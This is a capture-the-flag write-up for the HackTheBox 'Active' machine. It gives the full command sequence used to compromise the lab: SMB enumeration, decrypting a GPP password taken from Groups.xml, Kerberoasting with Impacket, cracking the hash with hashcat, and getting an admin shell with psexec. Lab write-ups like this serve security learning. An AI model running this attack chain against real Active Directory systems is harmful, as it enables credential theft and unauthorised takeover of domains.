# Active

## Goal

Deduce the vulnerability, exploit it to gain access, then escalate privileges

---

## Steps

---

Running `nmap -sS [TARGET_IP]` shows me multiple open ports that indicate SMB, so I use `smbmap -H [TARGET_IP]`, but that gets nothing. So I do:

```bash
enum4linux [TARGET_IP]
```

That shows anyone can see Replications, so I do:

```bash
smbclient -N //[TARGET_IP]/Replications
```

In there, I do:

```
recurse on
prompt off
mget *
```

Looking at the files I got, I see `Groups.xml`, so I check it with `nano /.../Groups.xml` and see a cleartext username and an encrypted cpassword. So I do:

```bash
gpp-decrypt -c [ENCRYPTED_GPP_PASSWORD]
```

And get the password:

```
password - [SERVICE_PASSWORD]
user - active.htb\[SERVICE_USER]
```

So next I do:

```bash
enum4linux -u "[SERVICE_USER]" -p "[SERVICE_PASSWORD]" [TARGET_IP]
```

I see I have access to the share "Users", so I do:

```bash
smbclient //[TARGET_IP]/Users -U [SERVICE_USER]%[SERVICE_PASSWORD]
```

I find the first flag in there. Next, I want to escalate my privileges, so I do research on TGS and find a vulnerability in it called a Kerberoasting attack. Using Impacket, I use the tool `GetUserSPNs.py` and do:

```bash
GetUserSPNs.py active.htb/[SERVICE_USER]:'[SERVICE_PASSWORD]' -dc-ip [TARGET_IP] -request
```

This gives me the output:

```
[TGS_HASH]
```

So then I put the hash in the file `hash.txt` and do:

```bash
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt.gz
```

Which gives me the password:

```
user - [ADMIN_USER]
pass - [ADMIN_PASSWORD]
```

Next, I generate a shell with:

```bash
psexec.py active.htb/[ADMIN_USER]:'[ADMIN_PASSWORD]'@[TARGET_IP]
```

And in there, I find the root flag.
